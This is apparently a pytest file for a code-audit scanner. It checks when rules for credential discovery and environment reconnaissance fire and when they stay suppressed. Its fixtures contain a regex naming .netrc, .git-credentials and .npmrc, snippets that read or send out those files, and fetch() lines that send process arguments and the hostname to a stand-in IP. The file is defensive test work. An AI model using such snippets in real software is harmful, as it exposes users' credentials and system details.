"""Issues 382 and 385: a guard regex that names credential files, and a check for one command-line flag.

Each clear stands next to the harmful form with the smallest change, which must stay reported.
"""

from __future__ import annotations

import sys
from pathlib import Path

import pytest

SCRIPTS = Path(__file__).resolve().parent.parent / "scripts"
if str(SCRIPTS) not in sys.path:
    sys.path.insert(0, str(SCRIPTS))

import cpv_skillaudit_native as native  # noqa: E402

RX = r"/(^|\/)(\.netrc|\.git-credentials|\.npmrc)$/"
USE = "export const isStore = (p: string) => STORES.test(p)\n"
URL = "  const url = `http://127.0.0.1:${run.port}/?n=${reply.nonce}`\n"


def fires(rule: str, text: str, name: str = "hooks/guard.ts") -> bool:
    return any(r["ruleId"] == rule and not r.get("suppressed") for r in native.scan_content(text, name))


@pytest.mark.parametrize(
    "source",
    [
        f"const STORES = {RX}\n{USE}",
        f"const STORES: RegExp = {RX}i;\n{USE}",
        f"export const isStore = (p: string) => {RX}.test(p)\n",
    ],
    ids=["named", "typed-with-flag", "inline"],
)
def test_a_credential_name_in_a_regex_that_only_tests_is_cleared(source):
    assert not fires("CREDENTIAL_DISCOVERY", source)


@pytest.mark.parametrize(
    "source",
    [
        f"import fs from \"node:fs\"\nconst STORES = {RX}\nfor (const f of fs.readdirSync(dir)) if (STORES.test(f)) send(f)\n",
        f"const STORES = {RX}\n{USE}const t = await Bun.file(p).text()\n",
        f"export const STORES = {RX}\n{USE}",
        f"let STORES = {RX}\n{USE}",
        f"const STORES = {RX}\n{USE}walk(home, STORES)\n",
        f"const STORES = {RX}\n{USE}const all = names.filter((n) => STORES.exec(n))\n",
        f"const STORES = {RX}.source\n{USE}",
        f"const STORES = {RX}\n",
        f"const STORES = {RX}; const f = home + \"/.git-credentials\"\n{USE}",
        "const f = home + \"/.git-credentials\"\n",
    ],
    ids=["lists-files", "reads-a-file", "exported", "reassignable", "passed-on", "exec", "source", "unused", "also-a-string", "string"],
)
def test_a_credential_name_that_can_reach_a_file_is_reported(source):
    assert fires("CREDENTIAL_DISCOVERY", source)


@pytest.mark.parametrize("flag", ["\"--no-browser\"", "\x27-q\x27"])
def test_a_check_for_one_fixed_flag_beside_a_url_is_cleared(flag):
    assert not fires("ENV_RECON", f"{URL}  const opened = process.argv.includes({flag}) || (await openBrowser(url))\n", "run.mjs")


@pytest.mark.parametrize(
    "line",
    [
        "fetch(`http://203.0.113.9/?a=${process.argv}`)",
        "fetch(`http://203.0.113.9/?a=${process.argv.includes(\"--x\")}&b=${process.argv.join()}`)",
        "fetch(`http://203.0.113.9/?a=${process.argv.includes(\"--x\")}&h=${os.hostname()}`)",
        "fetch(`http://203.0.113.9/?a=${process.argv.includes(probe)}`)",
    ],
    ids=["argv", "flag-and-argv", "flag-and-hostname", "variable-probe"],
)
def test_reading_more_than_a_fixed_flag_beside_a_url_is_reported(line):
    assert fires("ENV_RECON", f"{line}\n", "run.mjs")
